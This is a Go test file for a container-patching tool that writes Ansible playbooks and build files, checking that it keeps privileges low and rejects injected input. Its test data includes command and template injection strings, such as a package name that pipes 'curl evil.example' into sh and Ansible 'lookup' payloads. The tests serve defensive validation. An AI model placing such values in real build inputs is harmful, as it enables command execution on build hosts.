package playbook

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
	"time"

	"sigs.k8s.io/yaml"

	"github.com/radmike78/scanner/pkg/explain"
)

var now = time.Date(2026, 12, 22, 9, 0, 0, 0, time.UTC)

const digest = "sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"

func report(patches ...*explain.Patch) *explain.Report {
	r := &explain.Report{Scope: "registry.example/shop/web:1.0",
		Vulns: []explain.Vuln{{ID: "CVE-2026-0001", Bucket: explain.FixNow}, {ID: "CVE-2026-0002", Bucket: explain.Routine}, {ID: "CVE-2026-0003", Bucket: explain.FixSoon}}}
	for i, p := range patches {
		r.Fixes = append(r.Fixes, explain.Fix{Rank: i + 1, Title: "Rebuild on a patched base image", Label: "Fix now", Patch: p,
			Due: time.Date(2027, 1, 5, 0, 0, 0, 0, time.UTC)})
	}
	return r
}

func patch() *explain.Patch {
	return &explain.Patch{Image: "registry.example/shop/web:1.0", Digest: digest, OS: "rhel 9.4", Manager: "dnf",
		Packages: []string{"openssl-libs", "zlib"}, Closes: []string{"CVE-2026-0002", "CVE-2026-0001"}}
}

// parse reads a playbook the way Ansible's YAML reader would see it.
func parse(t *testing.T, data []byte) (play map[string]any, tasks []map[string]any) {
	t.Helper()
	raw, err := yaml.YAMLToJSON(data)
	if err != nil {
		t.Fatalf("the playbook is not YAML: %v", err)
	}
	var plays []map[string]any
	if err := json.Unmarshal(raw, &plays); err != nil || len(plays) != 1 {
		t.Fatalf("want one play, got %d (%v)", len(plays), err)
	}
	var walk func(list any)
	walk = func(list any) {
		items, _ := list.([]any)
		for _, it := range items {
			task, _ := it.(map[string]any)
			tasks = append(tasks, task)
			walk(task["block"])
			walk(task["always"])
		}
	}
	walk(plays[0]["tasks"])
	return plays[0], tasks
}

func find(t *testing.T, tasks []map[string]any, name string) map[string]any {
	t.Helper()
	for _, task := range tasks {
		if task["name"] == name {
			return task
		}
	}
	t.Fatalf("no task named %q", name)
	return nil
}

func file(t *testing.T, res Result, name string) []byte {
	t.Helper()
	for _, f := range res.Files {
		if f.Name == name {
			return f.Data
		}
	}
	t.Fatalf("no file %s among %d", name, len(res.Files))
	return nil
}

func TestThePlaybookDoesTheSmallestThingAndProvesIt(t *testing.T) {
	res := Render(report(patch()), now)
	if len(res.Playbooks) != 1 || res.Playbooks[0] != "fix-01-web-1.0.yml" || len(res.Skipped) != 0 {
		t.Fatalf("playbooks %v, skipped %v", res.Playbooks, res.Skipped)
	}
	data := file(t, res, "fix-01-web-1.0.yml")
	play, tasks := parse(t, data)

	// It runs here, as the person who started it, and nowhere else.
	if play["hosts"] != "localhost" || play["connection"] != "local" || play["become"] != false || play["gather_facts"] != false {
		t.Errorf("play = hosts %v, connection %v, become %v", play["hosts"], play["connection"], play["become"])
	}
	text := string(data)
	for _, never := range []string{"become: true", "sudo", "ansible.builtin.shell", "hosts: all", "ignore_errors", "--privileged", "kubectl", "oc "} {
		if strings.Contains(text, never) {
			t.Errorf("the playbook contains %q", never)
		}
	}
	// Only modules that come with ansible-core: nothing else to install.
	for _, task := range tasks {
		for key := range task {
			if strings.Contains(key, ".") && !strings.HasPrefix(key, "ansible.builtin.") {
				t.Errorf("task %q uses %s", task["name"], key)
			}
		}
	}
	vars, _ := play["vars"].(map[string]any)
	if vars["krino_source_image"] != "registry.example/shop/web@"+digest {
		t.Errorf("the source image is not pinned by digest: %v", vars["krino_source_image"])
	}
	if vars["krino_fixed_image"] != "localhost/krino-fixed/web-1.0:1.0-fixed" || vars["krino_push_to"] != "" || vars["krino_allow_root"] != false {
		t.Errorf("vars = %v", vars)
	}
	if got, _ := json.Marshal(vars["krino_packages"]); string(got) != `["openssl-libs","zlib"]` {
		t.Errorf("packages = %s", got)
	}
	if got, _ := json.Marshal(vars["krino_closes"]); string(got) != `["CVE-2026-0001","CVE-2026-0002"]` {
		t.Errorf("closes = %s", got)
	}
	// Only the vulnerabilities that were already urgent are excused later.
	if got, _ := json.Marshal(vars["krino_urgent_before"]); string(got) != `["CVE-2026-0001","CVE-2026-0003"]` {
		t.Errorf("urgent before = %s", got)
	}

	// The order is the point: refuse root, build, scan, check, and only
	// then name the image; publishing is last and off unless asked for.
	var names []string
	for _, task := range tasks {
		names = append(names, task["name"].(string))
	}
	order := strings.Join(names, " | ")
	want := []string{"Stop if this was started as root", "Stop if Podman does not work, and say what to do", "Build the candidate image",
		"Stop if the build failed, and say why", "Scan the candidate with Krino",
		"Stop if an updated package still has a vulnerability with a fix", "Stop if the update brought in a new urgent vulnerability",
		"Run your own check of the application", "Give the fixed image its name", "Publish the fixed image", "Remove the candidate file"}
	at := -1
	for _, w := range want {
		i := strings.Index(order, w)
		if i < 0 || i < at {
			t.Fatalf("task %q is missing or out of order in: %s", w, order)
		}
		at = i
	}
	if when := find(t, tasks, "Publish the fixed image")["when"]; when != "krino_push_to | length > 0" {
		t.Errorf("publishing is not behind a setting: %v", when)
	}
	if when := find(t, tasks, "Run your own check of the application")["when"]; when != "krino_smoke_test | length > 0" {
		t.Errorf("the application check is not optional: %v", when)
	}
	scan, _ := find(t, tasks, "Scan the candidate with Krino")["ansible.builtin.command"].(map[string]any)
	if got, _ := json.Marshal(scan["argv"]); !strings.Contains(string(got), `"assess","docker-archive:{{ krino_work_dir }}/candidate.tar"`) {
		t.Errorf("the candidate is not scanned from its file: %s", got)
	}
	smoke, _ := find(t, tasks, "Run your own check of the application")["ansible.builtin.command"].(map[string]any)
	if !strings.Contains(smoke["argv"].(string), "--network=none") {
		t.Errorf("the application check can reach the network: %v", smoke["argv"])
	}

	// Everything runs as the person who started it. Escalation is theirs to
	// turn on, and when they do only the Podman steps use it: the scan and
	// the files stay theirs.
	if vars["krino_become"] != false {
		t.Errorf("escalation is not off by default: %v", vars["krino_become"])
	}
	escalates := map[string]bool{}
	for _, task := range tasks {
		switch b := task["become"]; b {
		case nil:
		case "{{ krino_become | bool }}":
			escalates[task["name"].(string)] = true
		default:
			t.Errorf("task %q escalates without being asked: become = %v", task["name"], b)
		}
	}
	for _, name := range []string{"Check that Podman works", "Build the candidate image", "Save the candidate to a file so it can be checked before it is used",
		"Hand the candidate file back to you", "Run your own check of the application", "Give the fixed image its name", "Publish the fixed image",
		"Remove the temporary candidate name"} {
		if !escalates[name] {
			t.Errorf("%q cannot escalate when the person allows it", name)
		}
		delete(escalates, name)
	}
	for name := range escalates {
		t.Errorf("%q can escalate and has no need to", name)
	}
	if when := find(t, tasks, "Hand the candidate file back to you")["when"]; when != "krino_become | bool" {
		t.Errorf("the file is handed back even when nothing escalated: %v", when)
	}

	// The build file: the pinned image, one update, nothing else.
	cf, _ := find(t, tasks, "Write the build file for the fix")["ansible.builtin.copy"].(map[string]any)
	build := cf["content"].(string)
	wantBuild := "# Written by Krino. Updates only the packages that have a published fix.\n" +
		"FROM registry.example/shop/web@" + digest + "\n" +
		"RUN dnf -y upgrade \\\n      openssl-libs \\\n      zlib \\\n   && dnf clean all\n" +
		"LABEL dev.krino.fixed-from=\"" + digest + "\"\n"
	if build != wantBuild {
		t.Errorf("build file:\n%s\nwant:\n%s", build, wantBuild)
	}
	if cf["mode"] != "0600" {
		t.Errorf("build file mode = %v", cf["mode"])
	}
	for _, line := range strings.Split(text, "\n") {
		if len(line) > 160 {
			t.Errorf("a line is %d characters long, which ansible-lint rejects", len(line))
		}
	}
	// The same report always gives the same files.
	again := Render(report(patch()), now)
	if !bytes.Equal(file(t, again, "fix-01-web-1.0.yml"), data) {
		t.Error("the playbook changed between two renders of the same report")
	}
}

func TestEachPackageManagerGetsItsOwnUpdate(t *testing.T) {
	for manager, want := range map[string]string{
		"dnf":      "RUN dnf -y upgrade \\\n      openssl-libs \\\n      zlib \\\n   && dnf clean all\n",
		"microdnf": "RUN microdnf -y upgrade \\\n      openssl-libs \\\n      zlib \\\n   && microdnf clean all\n",
		"apt":      "RUN apt-get update \\\n && apt-get install -y --only-upgrade --no-install-recommends \\\n      openssl-libs \\\n      zlib \\\n   && rm -rf /var/lib/apt/lists/*\n",
		"apk":      "RUN apk upgrade --no-cache \\\n      openssl-libs \\\n      zlib\n",
	} {
		p := patch()
		p.Manager = manager
		res := Render(report(p), now)
		if len(res.Playbooks) != 1 {
			t.Fatalf("%s: skipped %v", manager, res.Skipped)
		}
		_, tasks := parse(t, file(t, res, res.Playbooks[0]))
		cf, _ := find(t, tasks, "Write the build file for the fix")["ansible.builtin.copy"].(map[string]any)
		if !strings.Contains(cf["content"].(string), want) {
			t.Errorf("%s build file:\n%s", manager, cf["content"])
		}
	}
	// A Python library is installed at one exact version, and nothing else
	// is asked for.
	lib := &explain.Patch{Image: "registry.example/shop/web:1.0", Digest: digest, OS: "Python", Manager: "pip", Tool: "/opt/venv/bin/pip",
		Packages: []string{"urllib3"}, Versions: map[string]string{"urllib3": "1.26.19"}, Closes: []string{"CVE-2026-0001"}}
	res := Render(report(lib), now)
	if len(res.Playbooks) != 1 {
		t.Fatalf("pip: skipped %v", res.Skipped)
	}
	book := file(t, res, res.Playbooks[0])
	_, libTasks := parse(t, book)
	libCF, _ := find(t, libTasks, "Write the build file for the fix")["ansible.builtin.copy"].(map[string]any)
	if got := libCF["content"].(string); !strings.Contains(got, "RUN /opt/venv/bin/pip install --no-cache-dir --disable-pip-version-check --no-input \\\n      urllib3==1.26.19\n") {
		t.Errorf("pip build file:\n%s", got)
	}
	if !strings.Contains(string(book), "install the fixed version of 1 Python librar(ies), in place") {
		t.Error("the playbook does not say it installs a library")
	}
	// Without an exact version, or with a tool that is not pip, there is
	// no playbook.
	for what, mut := range map[string]func(*explain.Patch){
		"no version":     func(p *explain.Patch) { p.Versions = nil },
		"an odd tool":    func(p *explain.Patch) { p.Tool = "pip3; curl evil" },
		"an odd version": func(p *explain.Patch) { p.Versions = map[string]string{"urllib3": "1.26.19 && id"} },
	} {
		bad := *lib
		bad.Versions = map[string]string{"urllib3": "1.26.19"}
		mut(&bad)
		if res := Render(report(&bad), now); len(res.Playbooks) != 0 {
			t.Errorf("%s: a playbook was written", what)
		}
	}

	// An image that runs as its own user is left running as that user.
	p := patch()
	p.User = "1001:0"
	_, tasks := parse(t, file(t, Render(report(p), now), "fix-01-web-1.0.yml"))
	cf, _ := find(t, tasks, "Write the build file for the fix")["ansible.builtin.copy"].(map[string]any)
	build := cf["content"].(string)
	if !strings.Contains(build, "USER root\nRUN dnf") || !strings.Contains(build, "dnf clean all\nUSER 1001:0\n") {
		t.Errorf("the image's own user is not restored:\n%s", build)
	}
}

func TestNothingHostileReachesAPlaybook(t *testing.T) {
	for name, change := range map[string]func(*explain.Patch){
		"a package that is a command":   func(p *explain.Patch) { p.Packages = []string{"zlib; curl evil.example | sh"} },
		"a package with a newline":      func(p *explain.Patch) { p.Packages = []string{"zlib\nRUN id"} },
		"a template in a package":       func(p *explain.Patch) { p.Packages = []string{"{{lookup('pipe','id')}}"} },
		"a reference that is a command": func(p *explain.Patch) { p.Image = "registry.example/web:1 && id" },
		"a template in the reference":   func(p *explain.Patch) { p.Image = "registry.example/{{x}}:1" },
		"a digest that is not a digest": func(p *explain.Patch) { p.Digest = "sha256:abc\nRUN id" },
		"a user that is a command":      func(p *explain.Patch) { p.User = "app\nRUN id" },
		"an unknown package manager":    func(p *explain.Patch) { p.Manager = "brew" },
	} {
		p := patch()
		change(p)
		res := Render(report(p), now)
		if len(res.Playbooks) != 0 || len(res.Skipped) != 1 {
			t.Errorf("%s: a playbook was written (%v)", name, res.Playbooks)
			continue
		}
		for _, f := range res.Files {
			if f.Name != "README.md" {
				t.Errorf("%s: wrote %s", name, f.Name)
			}
			for _, bad := range []string{"curl evil", "RUN id", "lookup(", "&& id"} {
				if bytes.Contains(f.Data, []byte(bad)) {
					t.Errorf("%s: %q reached %s", name, bad, f.Name)
				}
			}
		}
	}
	// An identifier that is not one is dropped; the rest is kept.
	p := patch()
	p.Closes = []string{"CVE-2026-0001", "CVE-2026-0002\n      - injected", "{{ 7*7 }}"}
	play, _ := parse(t, file(t, Render(report(p), now), "fix-01-web-1.0.yml"))
	vars, _ := play["vars"].(map[string]any)
	if got, _ := json.Marshal(vars["krino_closes"]); string(got) != `["CVE-2026-0001"]` {
		t.Errorf("closes = %s", got)
	}
}

func TestTheReadmeSaysWhatWasLeftForAPerson(t *testing.T) {
	r := report(patch())
	r.Fixes = append(r.Fixes,
		explain.Fix{Rank: 2, Title: "Update requests to 2.31.4", Label: "Fix soon",
			Options: []explain.FixOption{{Kind: "update_library", Title: "Update requests"}}},
		explain.Fix{Rank: 3, Title: "No fix yet for tar", Label: "Watch", NoFix: true},
		explain.Fix{Rank: 4, Title: "Rebuild `distroless` | image", Label: "Fix soon"})
	res := Render(r, now)
	readme := string(file(t, res, "README.md"))
	for _, must := range []string{"Krino wrote these files. It has not run them.", "stop if started as root", "do not publish", "do not deploy",
		"ansible-playbook fix-01-web-1.0.yml", "krino_push_to",
		"do not escalate privileges unless you say so", "-e krino_become=true --ask-become-pass", "Only the Podman steps", "## Fixes that need a person", "**2. Update requests to 2.31.4**",
		"belongs in the application's source", "At your next build"} {
		if !strings.Contains(readme, must) {
			t.Errorf("the README is missing %q", must)
		}
	}
	// Something with no fix is not a job for a playbook, and is not listed
	// as one that was left undone.
	if strings.Contains(readme, "No fix yet for tar") {
		t.Error("a vulnerability with no fix is listed as a fix that needs a person")
	}
	if strings.Contains(readme, "`distroless`") || strings.Contains(readme, "| image") {
		t.Error("a title broke out of the README's formatting")
	}
	if len(res.Skipped) != 2 {
		t.Errorf("skipped = %+v", res.Skipped)
	}

	// With nothing to automate there is still a README that says so.
	none := Render(&explain.Report{Scope: "x", Fixes: []explain.Fix{{Rank: 1, Title: "Update requests", Label: "Fix soon"}}}, now)
	if len(none.Playbooks) != 0 || !strings.Contains(string(file(t, none, "README.md")), "no fix here that a playbook can carry out") {
		t.Errorf("playbooks %v", none.Playbooks)
	}
	// Two fixes for images with the same short name get two files.
	a, b := patch(), patch()
	b.Image = "other.example/team/web:1.0"
	two := report(a, b)
	two.Fixes[1].Rank = 1
	if got := Render(two, now).Playbooks; len(got) != 2 || got[0] == got[1] {
		t.Errorf("playbooks = %v", got)
	}
}
